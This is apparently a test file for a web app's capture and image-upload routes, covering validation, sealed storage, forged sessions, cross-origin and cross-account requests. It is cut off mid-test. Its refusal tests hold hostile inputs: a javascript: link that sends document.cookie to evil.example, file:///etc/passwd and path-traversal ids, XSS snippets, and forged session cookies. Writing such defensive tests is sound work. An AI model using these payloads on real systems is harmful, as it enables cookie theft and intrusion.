import { AsyncLocalStorage } from "node:async_hooks";
import { randomUUID } from "node:crypto";

import { createServerClient } from "@supabase/ssr";
import { NextRequest } from "next/server";
import postgres from "postgres";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, inject, it, vi } from "vitest";

import { cookieOptions } from "@/lib/supabase/cookie-options";
import { JPEG_SAMPLE, WEBP_LOSSLESS_SAMPLE } from "@/lib/worker/enrichers/image-samples";

import { differentImages, expectOneStored, holdUploads, mixedImages } from "./held-uploads";
import { admin, createUserWithData, deleteUser, PNG, type TestUser } from "./helpers";
import { accountKeyOf, openedItemRow } from "./opened";
import { SEALED_SHAPE } from "./queue-helpers";
import { openStoredImage, SEALED_LABEL, SEALED_OVERHEAD } from "./sealed-files";

// These tests call the real route handlers, behind the real proxy, with real
// session cookies, against the local database and storage. The one stand-in is
// the cookie store: Next.js provides it inside a running server, so here it is
// a Map that plays the browser's cookie jar.
type Jar = Map<string, string>;
const jars = vi.hoisted(() => ({ current: undefined as unknown as AsyncLocalStorage<Map<string, string>> }));
jars.current = new AsyncLocalStorage<Jar>();

vi.mock("next/headers", () => ({
  cookies: async () => {
    const jar = jars.current.getStore() ?? new Map<string, string>();
    return {
      getAll: () => [...jar].map(([name, value]) => ({ name, value })),
      set: (name: string, value: string) => void (value ? jar.set(name, value) : jar.delete(name)),
    };
  },
}));

const local = inject("supabase");
// As the database's owner, for the one test that needs an account with no key.
const owner = postgres(local.dbUrl, { max: 1, onnotice: () => {} });
process.env.NEXT_PUBLIC_SUPABASE_URL = local.url;
process.env.NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY = local.anonKey;
// Capture must work with no service key in reach. If a capture module asked
// for one, these tests would fail here rather than quietly pass.
delete process.env.SUPABASE_SECRET_KEY;

const { proxy } = await import("@/proxy");
const { POST: captureRoute } = await import("@/app/api/capture/route");
const { POST: uploadRoute } = await import("@/app/api/capture/upload/route");
const { captureItem, storeUpload } = await import("@/lib/capture/capture");
const { IMAGE_TYPES, MAX_FILE_BYTES } = await import("@/lib/capture/schema");
const { CaptureBackendError, sessionContext } = await import("@/lib/capture/context");
const { handleUpload } = await import("@/lib/capture/handlers");
const { captureDeps } = await import("@/lib/capture/deps");

const HOST = "tuckaway.example";
const SITE = `https://${HOST}`;
const SENTINEL = "SENTINEL-c4e81b";
/** An item with no words of its own, as capture stores one. */
const NO_WORDS = { own_words: [], words_version: 1 };
const ROUTES = { "/api/capture": captureRoute, "/api/capture/upload": uploadRoute } as const;

type User = TestUser & { jar: Jar };

// User A is the attacker in the cross-account tests. User B is the victim.
let a: User;
let b: User;
let logLines: string[];
let logSpy: ReturnType<typeof vi.spyOn>;

function clientWithJar(jar: Jar) {
  return createServerClient(local.url, local.anonKey, {
    cookieOptions,
    cookies: {
      getAll: () => [...jar].map(([name, value]) => ({ name, value })),
      setAll(cookiesToSet) {
        for (const { name, value } of cookiesToSet) {
          if (value) jar.set(name, value);
          else jar.delete(name);
        }
      },
    },
  });
}

/** Sign an existing user in with an emailed-code session, as the app does, and keep the cookies. */
async function signIn(user: TestUser): Promise<User> {
  const account = await admin.auth.admin.getUserById(user.id);
  const email = account.data.user?.email;
  if (!email) throw new Error("sign in: the test user has no email");
  const link = await admin.auth.admin.generateLink({ type: "magiclink", email });
  const code = link.data.properties?.email_otp;
  if (!code) throw new Error(`sign in: ${link.error?.message}`);
  const jar: Jar = new Map();
  const { error } = await clientWithJar(jar).auth.verifyOtp({ email, token: code, type: "email" });
  if (error || jar.size === 0) throw new Error(`sign in: ${error?.message ?? "no session cookie"}`);
  return { ...user, jar };
}

type SendOptions = {
  headers?: Record<string, string | null>;
  raw?: BodyInit;
  skipProxy?: boolean;
  query?: string;
  /** Called in place of the route handler, behind the same proxy and cookie jar. */
  via?: (request: NextRequest) => Promise<Response>;
};

/** One request the way the app receives it: through the proxy, then the route handler. */
async function send(user: User | null, path: keyof typeof ROUTES, body: unknown, options: SendOptions = {}): Promise<Response> {
  const jar = user?.jar ?? new Map<string, string>();
  const headers = new Headers({ host: HOST, origin: SITE, "content-type": "application/json" });
  if (jar.size > 0) headers.set("cookie", [...jar].map(([name, value]) => `${name}=${value}`).join("; "));
  for (const [name, value] of Object.entries(options.headers ?? {})) {
    if (value === null) headers.delete(name);
    else headers.set(name, value);
  }
  const request = new NextRequest(`${SITE}${path}${options.query ?? ""}`, { method: "POST", headers, body: options.raw ?? JSON.stringify(body) });

  if (!options.skipProxy) {
    const gate = await proxy(request);
    if (gate.headers.get("x-middleware-next") !== "1") return gate;
  }
  return jars.current.run(jar, () => (options.via ?? ROUTES[path])(request));
}

const capture = (user: User | null, body: unknown, options?: SendOptions) => send(user, "/api/capture", body, options);
/** An image's bytes to the app's upload route, as the add sheet sends them (USE-101). */
const upload = (user: User | null, bytes: Uint8Array, contentType: string, options: SendOptions & { id?: string } = {}) =>
  send(user, "/api/capture/upload", null, {
    ...options,
    query: options.query ?? (options.id ? `?id=${options.id}` : ""),
    raw: bytes as BodyInit,
    headers: { "content-type": contentType, ...options.headers },
  });

type ItemRow = {
  id: string;
  user_id: string;
  kind: string;
  status: string;
  source_url: string | null;
  file_path: string | null;
  user_note: string | null;
  skip_ai: boolean;
};

// Sealed only since USE-143; read back opened, under the readable names.
const ITEM_COLUMNS = "id, user_id, kind, status, source_url_sealed, file_path, user_note_sealed, skip_ai";

/** A row as stored: its link and note sealed. */
type StoredRow = Omit<ItemRow, "source_url" | "user_note"> & { source_url_sealed: string | null; user_note_sealed: string | null };

/** A stored row with its link and note opened; null where none is stored. */
async function openRow(row: StoredRow): Promise<ItemRow> {
  // The sealed columns come back opened under the readable names, and gone.
  const opened = (await openedItemRow(row)) as unknown as ItemRow;
  return { ...opened, source_url: opened.source_url ?? null, user_note: opened.user_note ?? null };
}

async function itemsOf(user: TestUser): Promise<StoredRow[]> {
  const { data, error } = await admin.from("items").select(ITEM_COLUMNS).eq("user_id", user.id).order("created_at");
  if (error) throw new Error(`items: ${error.message}`);
  return data as StoredRow[];
}

/** The items a test added, opened: everything except the two each user starts with. */
async function added(user: TestUser): Promise<ItemRow[]> {
  return Promise.all((await itemsOf(user)).filter((item) => item.id !== user.itemId && item.id !== user.imageItemId).map(openRow));
}

async function itemById(id: string): Promise<ItemRow | null> {
  const { data, error } = await admin.from("items").select(ITEM_COLUMNS).eq("id", id).maybeSingle();
  if (error) throw new Error(`item: ${error.message}`);
  return data && openRow(data as StoredRow);
}

async function jobsFor(itemId: string): Promise<{ status: string; kind: string; user_id: string }[]> {
  const { data, error } = await admin.from("jobs").select("status, kind, user_id").eq("item_id", itemId);
  if (error) throw new Error(`jobs: ${error.message}`);
  return data;
}

async function capturesCounted(user: TestUser): Promise<number> {
  const { data, error } = await admin.from("usage").select("captures").eq("user_id", user.id);
  if (error) throw new Error(`usage: ${error.message}`);
  return data.reduce((sum, row) => sum + row.captures, 0);
}

async function filesOf(user: TestUser): Promise<string[]> {
  const { data, error } = await admin.storage.from("items").list(user.id, { limit: 1000 });
  if (error) throw new Error(`files: ${error.message}`);
  return data.map((file) => `${user.id}/${file.name}`).sort();
}

/** Everything a user owns, as text, to prove that nothing of theirs changed. */
async function snapshot(user: TestUser): Promise<string> {
  const tables: Record<string, unknown> = { files: await filesOf(user) };
  for (const table of ["items", "item_content", "jobs", "usage"] as const) {
    const { data, error } = await admin.from(table).select("*").eq("user_id", user.id).order(table === "usage" ? "day" : table === "item_content" ? "item_id" : "id");
    if (error) throw new Error(`snapshot ${table}: ${error.message}`);
    tables[table] = data;
  }
  return JSON.stringify(tables);
}

/** A whole image of each accepted type: the upload route checks that the bytes are the type they are sent as (USE-140). */
const IMAGES: Readonly<Record<string, Uint8Array>> = { "image/png": PNG, "image/jpeg": JPEG_SAMPLE, "image/webp": WEBP_LOSSLESS_SAMPLE };

/** Store an image through the app and return its id. */
async function stored(user: User, contentType: string, bytes: Uint8Array = IMAGES[contentType], id?: string): Promise<string> {
  const response = await upload(user, bytes, contentType, { id });
  if (response.status !== 201) throw new Error(`upload: ${response.status}`);
  return (await response.json()).id;
}

async function cleanUp(user: TestUser | undefined) {
  if (!user) return;
  // Deleting an item removes its job with it, so no queued work is left behind.
  const stray = (await itemsOf(user)).filter((item) => item.id !== user.itemId && item.id !== user.imageItemId).map((item) => item.id);
  if (stray.length > 0) await admin.from("items").delete().in("id", stray).eq("user_id", user.id);
  const files = (await filesOf(user)).filter((path) => path !== user.filePath);
  if (files.length > 0) await admin.storage.from("items").remove(files);
}

beforeAll(async () => {
  const [alice, bob] = await Promise.all([createUserWithData("capture-alice"), createUserWithData("capture-bob")]);
  [a, b] = await Promise.all([signIn(alice), signIn(bob)]);
});

beforeEach(() => {
  logLines = [];
  logSpy = vi.spyOn(console, "log").mockImplementation((line: unknown) => void logLines.push(String(line)));
});

afterEach(async () => {
  logSpy.mockRestore();
  await Promise.all([cleanUp(a), cleanUp(b)]);
});

afterAll(async () => {
  // The seeded items still have queued jobs; deleting the users removes them.
  await Promise.all([cleanUp(a), cleanUp(b)]);
  await Promise.all([deleteUser(a), deleteUser(b)]);
  await owner.end();
});

describe("saving a link or a note", () => {
  it("saves a link as pending, with one queued job and one counted capture", async () => {
    const before = await capturesCounted(a);
    const response = await capture(a, { kind: "link", url: "https://example.com/an-article?x=1" });
    expect(response.status).toBe(201);
    const body = await response.json();
    // A session is told what was stored; the owner's setting is off here.
    expect(body).toEqual({ id: expect.stringMatching(/^[0-9a-f-]{36}$/), status: "saved", skipAi: false });

    expect(await added(a)).toEqual([
      { id: body.id, user_id: a.id, kind: "link", status: "pending", source_url: "https://example.com/an-article?x=1", file_path: null, user_note: null, skip_ai: false },
    ]);
    expect(await jobsFor(body.id)).toEqual([{ status: "queued", kind: "enrich", user_id: a.id }]);
    expect(await capturesCounted(a)).toBe(before + 1);
  });

  it("saves a note the same way", async () => {
    const before = await capturesCounted(a);
    const response = await capture(a, { kind: "note", note: "the door code is in the blue folder" });
    expect(response.status).toBe(201);
    const { id } = await response.json();

    expect(await added(a)).toEqual([
      { id, user_id: a.id, kind: "note", status: "pending", source_url: null, file_path: null, user_note: "the door code is in the blue folder", skip_ai: false },
    ]);
    expect(await jobsFor(id)).toEqual([{ status: "queued", kind: "enrich", user_id: a.id }]);
    expect(await capturesCounted(a)).toBe(before + 1);
  });

  it("keeps a note sent with a link", async () => {
    const { id } = await (await capture(a, { kind: "link", url: "https://example.com/", note: "for the trip" })).json();
    expect(await itemById(id)).toMatchObject({ kind: "link", user_note: "for the trip" });
  });

  it.each([
    ["link", { kind: "link", url: "https://example.com/private" }],
    ["note", { kind: "note", note: "do not send this anywhere" }],
  ])('saves a %s marked "don\'t analyze" as ready, with no job', async (_kind, body) => {
    const response = await capture(a, { ...body, skipAi: true });
    expect(response.status).toBe(201);
    const { id } = await response.json();
    expect(await itemById(id)).toMatchObject({ status: "ready", skip_ai: true, user_id: a.id });
    expect(await jobsFor(id)).toEqual([]);
  });

  it("saves ten items in a row, each in under a second", async () => {
    const times: number[] = [];
    for (let n = 0; n < 10; n += 1) {
      const started = performance.now();
      const response = await capture(a, n % 2 ? { kind: "note", note: `note ${n}` } : { kind: "link", url: `https://example.com/${n}` });
      times.push(performance.now() - started);
      expect(response.status).toBe(201);
    }
    expect(await added(a)).toHaveLength(10);
    expect(Math.max(...times)).toBeLessThan(1000);
  });

  it("saves the longest note when every character is written as a JSON escape", async () => {
    // 10,000 characters outside the basic plane, each as two \uXXXX escapes: 120,000 bytes.
    const raw = `{"kind":"note","note":"${"\\ud83d\\ude00".repeat(10_000)}"}`;
    expect(Buffer.byteLength(raw)).toBeGreaterThan(120_000);
    const response = await capture(a, null, { raw });
    expect(response.status).toBe(201);
    const { id } = await response.json();
    expect((await itemById(id))?.user_note).toBe("😀".repeat(10_000));
  });

  // Known and left as it is: `trim` does not count a zero-width space as
  // blank, so a note of nothing else is saved. It is the owner's own item.
  it("accepts a note that holds only a zero-width space", async () => {
    const response = await capture(a, { kind: "note", note: "\u200b" });
    expect(response.status).toBe(201);
  });

  it("accepts a link and a note exactly at the database's limits", async () => {
    // Proves the endpoint counts the way the database does: a request it
    // accepts is never then refused by a column check.
    const url = "https://example.com/" + "a".repeat(2048 - "https://example.com/".length);
    const link = await capture(a, { kind: "link", url });
    expect(link.status).toBe(201);
    const note = await capture(a, { kind: "note", note: "😀".repeat(10_000) });
    expect(note.status).toBe(201);
    expect(await added(a)).toHaveLength(2);
  });
});

describe("saving the same request twice", () => {
  it("makes one item and one job, and answers the repeat with 200", async () => {
    const id = randomUUID();
    const before = await capturesCounted(a);
    const first = await capture(a, { kind: "note", note: "once", id });
    const second = await capture(a, { kind: "note", note: "once", id });
    expect([first.status, second.status]).toEqual([201, 200]);
    expect(await second.json()).toEqual({ id, status: "saved", skipAi: false });

    expect(await added(a)).toHaveLength(1);
    expect(await jobsFor(id)).toHaveLength(1);
    expect(await capturesCounted(a)).toBe(before + 1);
  });

  it("keeps the first content when the repeat says something else", async () => {
    const id = randomUUID();
    await capture(a, { kind: "note", note: "the original", id });
    const replay = await capture(a, { kind: "link", url: "https://example.com/other", note: "changed", skipAi: true, id });
    expect(replay.status).toBe(200);
    expect(await replay.text()).not.toContain("original");

    expect(await added(a)).toEqual([
      { id, user_id: a.id, kind: "note", status: "pending", source_url: null, file_path: null, user_note: "the original", skip_ai: false },
    ]);
    expect(await jobsFor(id)).toHaveLength(1);
  });

  it("makes one item when the same request arrives twice at once", async () => {
    const id = randomUUID();
    const replies = await Promise.all([capture(a, { kind: "note", note: "tap", id }), capture(a, { kind: "note", note: "tap", id })]);
    expect(replies.map((response) => response.status).sort()).toEqual([200, 201]);
    expect(await added(a)).toHaveLength(1);
    expect(await jobsFor(id)).toHaveLength(1);
  });

  it("treats an id in capitals as the same id", async () => {
    const id = randomUUID();
    await capture(a, { kind: "note", note: "x", id });
    const again = await capture(a, { kind: "note", note: "x", id: id.toUpperCase() });
    expect(again.status).toBe(200);
    expect(await again.json()).toEqual({ id, status: "saved", skipAi: false });
  });
});

describe("saving an image", () => {
  it("takes the bytes through the app, stores them in the caller's folder, and saves an item that points at it", async () => {
    const response = await upload(a, PNG, "image/png");
    expect(response.status).toBe(201);
    const { id, status } = await response.json();
    expect(status).toBe("uploaded");
    const path = `${a.id}/${id}.png`;
    // Storing saves no item; the file is there, in A's folder, and nothing more.
    expect(await added(a)).toEqual([]);
    expect(await filesOf(a)).toEqual([a.filePath, path].sort());

    const before = await capturesCounted(a);
    const saved = await capture(a, { kind: "image", id, contentType: "image/png", note: "receipt" });
    expect(saved.status).toBe(201);
    expect(await saved.json()).toEqual({ id, status: "saved", skipAi: false });
    expect(await added(a)).toEqual([
      { id, user_id: a.id, kind: "image", status: "pending", source_url: null, file_path: path, user_note: "receipt", skip_ai: false },
    ]);
    expect(await jobsFor(id)).toEqual([{ status: "queued", kind: "enrich", user_id: a.id }]);
    expect(await capturesCounted(a)).toBe(before + 1);

    // Stored sealed (USE-140): a file labelled as sealed, 29 bytes longer,
    // holding nothing of the picture in the clear, which opens with the
    // account's key for this item to the picture byte for byte. Read with the
    // service key: no session downloads straight from storage since USE-133.
    const file = await admin.storage.from("items").download(path);
    const raw = Buffer.from(await file.data!.arrayBuffer());
    expect(raw.length).toBe(PNG.length + SEALED_OVERHEAD);
    expect(raw.includes(PNG.subarray(16, 48))).toBe(false);
    expect((await openStoredImage(a.id, id, raw)).equals(PNG)).toBe(true);
    expect((await a.client.storage.from("items").info(path)).data?.contentType).toBe(SEALED_LABEL);
  });

  it.each([
    ["image/jpeg", "jpg"],
    ["image/webp", "webp"],
  ])("saves %s under .%s", async (contentType, extension) => {
    const id = await stored(a, contentType);
    expect((await capture(a, { kind: "image", id, contentType })).status).toBe(201);
    expect(await itemById(id)).toMatchObject({ file_path: `${a.id}/${id}.${extension}` });
  });

  it("never overwrites: the same id again answers upload_exists and keeps the first file", async () => {
    const id = await stored(a, "image/png");
    const other = Buffer.concat([PNG, Buffer.from("changed")]);
    const again = await upload(a, other, "image/png", { id });
    expect(again.status).toBe(409);
    expect((await again.json()).error).toBe("upload_exists");
    const kept = await admin.storage.from("items").download(`${a.id}/${id}.png`);
    expect((await openStoredImage(a.id, id, Buffer.from(await kept.data!.arrayBuffer()))).equals(PNG)).toBe(true);
  });

  // USE-131: uploads of one new id at the same moment. Each is held after
  // the route's own look for the file until all six have looked, so storage
  // decides every time, however busy the machine is (held-uploads.ts).
  it("stores one file when six uploads of one new id all get past the route's look: one 201, five upload_exists, none overwritten", async () => {
    const id = randomUUID();
    const images = differentImages(6);
    const held = holdUploads(captureDeps, images.length);
    const replies = await Promise.all(images.map((bytes) => upload(a, bytes, "image/png", { id, via: (request) => held.handle(request, handleUpload) })));
    held.expectStorageDecided();
    await expectOneStored(a.id, id, images, replies);
  });

  it("stores one file when six uploads of one new id are sent at once to the route as it is", async () => {
    const id = randomUUID();
    const images = differentImages(6);
    const replies = await Promise.all(images.map((bytes) => upload(a, bytes, "image/png", { id })));
    await expectOneStored(a.id, id, images, replies);
  });

  // USE-217: one id holds one file, whatever type it is sent as.
  it("stores one file for an id sent as PNG, then JPEG, then WebP: 201, then 409 upload_exists twice, and the PNG's confirm saves it", async () => {
    const id = randomUUID();
    const replies: Response[] = [];
    for (const contentType of ["image/png", "image/jpeg", "image/webp"]) replies.push(await upload(a, IMAGES[contentType], contentType, { id }));
    expect(replies.map((reply) => reply.status)).toEqual([201, 409, 409]);
    for (const reply of replies.slice(1)) expect((await reply.json()).error).toBe("upload_exists");
    expect((await filesOf(a)).filter((file) => file.startsWith(`${a.id}/${id}.`))).toEqual([`${a.id}/${id}.png`]);
    const kept = await admin.storage.from("items").download(`${a.id}/${id}.png`);
    expect((await openStoredImage(a.id, id, Buffer.from(await kept.data!.arrayBuffer()))).equals(PNG)).toBe(true);
    expect((await capture(a, { kind: "image", id, contentType: "image/png" })).status).toBe(201);
    expect(await itemById(id)).toMatchObject({ kind: "image", file_path: `${a.id}/${id}.png` });
  });

  // USE-217, line 2: uploads of one new id at the same moment, declared as
  // JPEG, PNG and WebP in turn. Held after the route's look under all three
  // names until all have looked, storage decides each one (held-uploads.ts);
  // sent as they are, the look may decide some.
  describe.each([6, 12, 20])("%i uploads of one new id at the same moment, as JPEG, PNG and WebP in turn (USE-217)", (count) => {
    it("store one file when all get past the route's look: one 201, every other upload_exists, none overwritten", async () => {
      const id = randomUUID();
      const images = mixedImages(count);
      const held = holdUploads(captureDeps, count);
      const replies = await Promise.all(images.map(({ contentType, bytes }) => upload(a, bytes, contentType, { id, via: (request) => held.handle(request, handleUpload) })));
      held.expectStorageDecided();
      await expectOneStored(a.id, id, images, replies);
    });

    it("store one file when sent to the route as it is", async () => {
      const id = randomUUID();
      const images = mixedImages(count);
      const replies = await Promise.all(images.map(({ contentType, bytes }) => upload(a, bytes, contentType, { id })));
      await expectOneStored(a.id, id, images, replies);
    });
  });

  it("goes on to save after a retry whose first answer was lost: the retry gets 409 upload_exists, and its confirm saves the item (USE-217, line 3)", async () => {
    const id = await stored(a, "image/jpeg");
    const retry = await upload(a, JPEG_SAMPLE, "image/jpeg", { id });
    expect([retry.status, (await retry.json()).error]).toEqual([409, "upload_exists"]);
    expect((await capture(a, { kind: "image", id, contentType: "image/jpeg" })).status).toBe(201);
    expect(await itemById(id)).toMatchObject({ kind: "image", file_path: `${a.id}/${id}.jpg` });
  });

  it("hands out no upload link, so nothing but the app can write the bytes", async () => {
    const response = await upload(a, PNG, "image/png");
    const body = await response.json();
    expect(Object.keys(body).sort()).toEqual(["id", "status"]);
    expect(JSON.stringify(body)).not.toContain("/storage/");
  });

  it("refuses to save when nothing was uploaded", async () => {
    const response = await capture(a, { kind: "image", id: randomUUID(), contentType: "image/png" });
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("upload_missing");
    expect(await added(a)).toEqual([]);
  });

  it("takes an image of exactly 4 MB, and refuses one byte more before storing anything", async () => {
    expect(MAX_FILE_BYTES).toBe(4 * 1024 * 1024);
    const pngOf = (size: number) => Buffer.concat([PNG.subarray(0, 8), Buffer.alloc(size - 8)]);
    const atCap = await upload(a, pngOf(MAX_FILE_BYTES), "image/png");
    expect(atCap.status).toBe(201);
    const over = await upload(a, pngOf(MAX_FILE_BYTES + 1), "image/png");
    expect(over.status).toBe(413);
    expect((await over.json()).error).toBe("file_too_large");
    expect(await filesOf(a)).toEqual([a.filePath, `${a.id}/${(await atCap.json()).id}.png`].sort());
  });

  it.each(["image/gif", "image/svg+xml", "text/html", "application/pdf", "application/octet-stream", "application/json"])(
    "refuses a %s upload before storing anything",
    async (contentType) => {
      const response = await upload(a, Buffer.from("<svg onload=alert(1)>"), contentType);
      expect(response.status).toBe(415);
      expect((await response.json()).error).toBe("unsupported_file_type");
      expect(await filesOf(a)).toEqual([a.filePath]);
    },
  );

  it("refuses an empty upload", async () => {
    const response = await upload(a, new Uint8Array(0), "image/png");
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("empty_request");
    expect(await filesOf(a)).toEqual([a.filePath]);
  });

  it("looks for the file the confirm names by its type: another type finds nothing", async () => {
    const id = await stored(a, "image/webp");
    const asPng = await capture(a, { kind: "image", id, contentType: "image/png" });
    expect((await asPng.json()).error).toBe("upload_missing");
    expect(await added(a)).toEqual([]);
  });

  // Threat 18, since USE-140: once sealed, storage can't tell what a file is,
  // so the upload checks the image itself before it is sealed. The worker's
  // image step still checks the bytes before anything is sent to a model
  // (tests/db/image.test.ts), and the image route after it opens a file.
  it.each([
    ["HTML", "image/png", Buffer.from("<html><script>alert(1)</script>")],
    ["an SVG", "image/png", Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>')],
    ["a text file", "image/jpeg", Buffer.from("made-up notes, saved as a text file and renamed to end in .jpg")],
    ["a PNG", "image/jpeg", PNG],
    ["a JPEG", "image/webp", Buffer.from(JPEG_SAMPLE)],
  ])("looks inside the file: %s sent as %s is refused with 415, nothing is stored, and no key is made (USE-140)", async (_name, contentType, bytes) => {
    const fresh = await signIn(await createUserWithData("capture-typed"));
    try {
      // Its seed items are sealed (USE-143), which made its key; taken away
      // here, as the database owner, so the upload starts from an account
      // that has none. The seed items are not read.
      await owner`delete from public.account_keys where user_id = ${fresh.id}`;
      expect(await accountKeyOf(fresh.id)).toBeNull();
      const response = await upload(fresh, bytes, contentType);
      expect(response.status).toBe(415);
      expect((await response.json()).error).toBe("unsupported_file_type");
      expect(await filesOf(fresh)).toEqual([fresh.filePath]);
      expect(await accountKeyOf(fresh.id)).toBeNull();
      // The same account's real image is stored, and makes its key.
      expect((await upload(fresh, IMAGES[contentType], contentType)).status).toBe(201);
      expect(await accountKeyOf(fresh.id)).not.toBeNull();
    } finally {
      await cleanUp(fresh);
      await deleteUser(fresh);
    }
  });

  it('saves an image marked "don\'t analyze" as ready, with no job', async () => {
    const id = await stored(a, "image/png");
    expect((await capture(a, { kind: "image", id, contentType: "image/png", skipAi: true })).status).toBe(201);
    expect(await itemById(id)).toMatchObject({ status: "ready", skip_ai: true });
    expect(await jobsFor(id)).toEqual([]);
  });

  it("answers a repeated confirm with 200 and makes one item", async () => {
    const id = await stored(a, "image/png");
    const first = await capture(a, { kind: "image", id, contentType: "image/png" });
    const second = await capture(a, { kind: "image", id, contentType: "image/png" });
    expect([first.status, second.status]).toEqual([201, 200]);
    expect(await added(a)).toHaveLength(1);
    expect(await jobsFor(id)).toHaveLength(1);
  });
});

describe("bad input is refused and nothing is saved", () => {
  it.each([
    ["an ftp link", { kind: "link", url: "ftp://example.com/file" }, "unsupported_url_scheme"],
    ["a javascript link", { kind: "link", url: "javascript:fetch('//evil.example/'+document.cookie)" }, "unsupported_url_scheme"],
    ["a data link", { kind: "link", url: "data:text/html;base64,PHNjcmlwdD4=" }, "unsupported_url_scheme"],
    ["a file link", { kind: "link", url: "file:///etc/passwd" }, "unsupported_url_scheme"],
    ["a link that is not one", { kind: "link", url: "example dot com" }, "invalid_url"],
    ["an over-long link", { kind: "link", url: "https://example.com/" + "a".repeat(2029) }, "url_too_long"],
    ["a link with a password", { kind: "link", url: "https://owner:hunter2@example.com/" }, "url_has_credentials"],
    ["an over-long note", { kind: "note", note: "a".repeat(10_001) }, "note_too_long"],
    ["an over-long note on a link", { kind: "link", url: "https://example.com/", note: "😀".repeat(10_001) }, "note_too_long"],
    ["a blank note", { kind: "note", note: "   \n\t  " }, "empty_note"],
    ["a note with a NUL character", { kind: "note", note: "before\u0000after" }, "invalid_note"],
    ["an empty object", {}, "empty_request"],
    ["no kind", { note: "x" }, "invalid_kind"],
    ["a GIF", { kind: "image", id: randomUUID(), contentType: "image/gif" }, "unsupported_file_type"],
    ["an id that is a path", { kind: "note", note: "x", id: "../../etc/passwd" }, "invalid_id"],
  ])("refuses %s with its own reason", async (_name, body, code) => {
    const response = await capture(a, body);
    expect(response.status).toBe(400);
    const json = await response.json();
    expect(json.error).toBe(code);
    expect(json.message.length).toBeGreaterThan(10);
    expect(await added(a)).toEqual([]);
  });

  it("refuses an empty body", async () => {
    const response = await capture(a, null, { raw: "" });
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("empty_request");
    expect(await added(a)).toEqual([]);
  });

  it("refuses a body over the size cap", async () => {
    const response = await capture(a, { kind: "note", note: "a".repeat(160_000) });
    expect(response.status).toBe(413);
    expect((await response.json()).error).toBe("body_too_large");
    expect(await added(a)).toEqual([]);
  });
});

describe("a signed-out request", () => {
  // Since USE-17 the proxy lets the two capture paths through, because a device
  // with a capture token has no session. The handlers are the gate; the
  // assertions in this block did not change.
  it("is turned away", async () => {
    for (const response of [await capture(null, { kind: "note", note: "x" }), await upload(null, PNG, "image/png")]) {
      expect(response.status).toBe(401);
    }
  });

  it("gets the same 401 body with the proxy in front and without it", async () => {
    const fromProxy = await capture(null, { kind: "note", note: "x" });
    const fromHandler = await capture(null, { kind: "note", note: "x" }, { skipProxy: true });
    expect([fromProxy.status, fromHandler.status]).toEqual([401, 401]);
    const body = await fromProxy.json();
    expect(body).toEqual({ error: "unauthorized", message: "Sign in first." });
    expect(await fromHandler.json()).toEqual(body);
  });

  it("is refused by the handlers themselves when the proxy is not in front", async () => {
    const before = [await snapshot(a), await snapshot(b)];
    const saved = await capture(null, { kind: "note", note: "x" }, { skipProxy: true });
    const link = await upload(null, PNG, "image/png", { skipProxy: true });
    for (const response of [saved, link]) {
      expect(response.status).toBe(401);
      expect((await response.json()).error).toBe("unauthorized");
    }
    expect([await snapshot(a), await snapshot(b)]).toEqual(before);
  });

  it("is refused with a session cookie that was made up or changed", async () => {
    const name = [...a.jar.keys()][0];
    const forged: User = { ...a, jar: new Map([[name, "base64-" + Buffer.from(JSON.stringify({ access_token: "x.y.z", refresh_token: "r", user: { id: b.id } })).toString("base64url")]]) };
    // The real cookie with one character of the signature changed.
    const real = [...a.jar.values()].join("");
    const session = JSON.parse(Buffer.from(real.slice("base64-".length), "base64url").toString("utf8"));
    // Not the last character: its low bits are padding and decode to the same bytes.
    const at = session.access_token.length - 20;
    const swapped = session.access_token[at] === "A" ? "B" : "A";
    session.access_token = session.access_token.slice(0, at) + swapped + session.access_token.slice(at + 1);
    session.refresh_token = "not-a-refresh-token";
    const tampered: User = { ...a, jar: new Map([[name.replace(/\.\d+$/, ""), "base64-" + Buffer.from(JSON.stringify(session)).toString("base64url")]]) };

    for (const user of [forged, tampered]) {
      for (const skipProxy of [false, true]) {
        const response = await capture(user, { kind: "note", note: "x" }, { skipProxy });
        expect(response.status, `${user === forged ? "forged" : "tampered"}, proxy ${skipProxy ? "off" : "on"}`).toBe(401);
      }
    }
    expect(await added(a)).toEqual([]);
    expect(await added(b)).toEqual([]);
  });
});

describe("a request from another site", () => {
  it.each([
    ["another site's origin", { origin: "https://evil.example" }],
    ["no Origin header", { origin: null }],
    ["the null origin", { origin: "null" }],
    ["a look-alike origin", { origin: `https://${HOST}.evil.example` }],
    ["a cross-site mark from the browser", { "sec-fetch-site": "cross-site" }],
  ])("is refused with a real session cookie and %s", async (_name, headers) => {
    const saved = await capture(a, { kind: "note", note: "planted" }, { headers });
    const link = await upload(a, PNG, "image/png", { headers });
    for (const response of [saved, link]) {
      expect(response.status).toBe(403);
      expect((await response.json()).error).toBe("forbidden_origin");
    }
    expect(await added(a)).toEqual([]);
  });

  it.each(["text/plain", "application/x-www-form-urlencoded", "multipart/form-data; boundary=x"])(
    "is refused as %s, the types a plain form can send",
    async (type) => {
      const response = await capture(a, null, { raw: JSON.stringify({ kind: "note", note: "planted" }), headers: { "content-type": type } });
      expect(response.status).toBe(415);
      expect(await added(a)).toEqual([]);
    },
  );
});

describe("cross-account", () => {
  // Without this, the "cannot" tests below would pass if capture saved nothing at all.
  it("lets each user save their own items", async () => {
    const [mine, theirs] = await Promise.all([capture(a, { kind: "note", note: "mine" }), capture(b, { kind: "note", note: "theirs" })]);
    expect([mine.status, theirs.status]).toEqual([201, 201]);
    expect((await added(a)).map((item) => item.user_note)).toEqual(["mine"]);
    expect((await added(b)).map((item) => item.user_note)).toEqual(["theirs"]);
  });

  it.each([
    ["user_id", () => ({ user_id: b.id })],
    ["userId", () => ({ userId: b.id })],
    ["owner", () => ({ owner: b.id })],
    ["status", () => ({ status: "ready" })],
    ["file_path", () => ({ file_path: b.filePath })],
    // Written only by the worker, from the fetcher's result (USE-57).
    ["final_url", () => ({ kind: "link", url: "https://example.com/saved", final_url: "https://elsewhere.example/" })],
    ["finalUrl", () => ({ kind: "link", url: "https://example.com/saved", finalUrl: "https://elsewhere.example/" })],
  ])("refuses a request that sets %s", async (_field, extra) => {
    const before = await snapshot(b);
    const response = await capture(a, { kind: "note", note: "planted", ...extra() });
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("unknown_field");
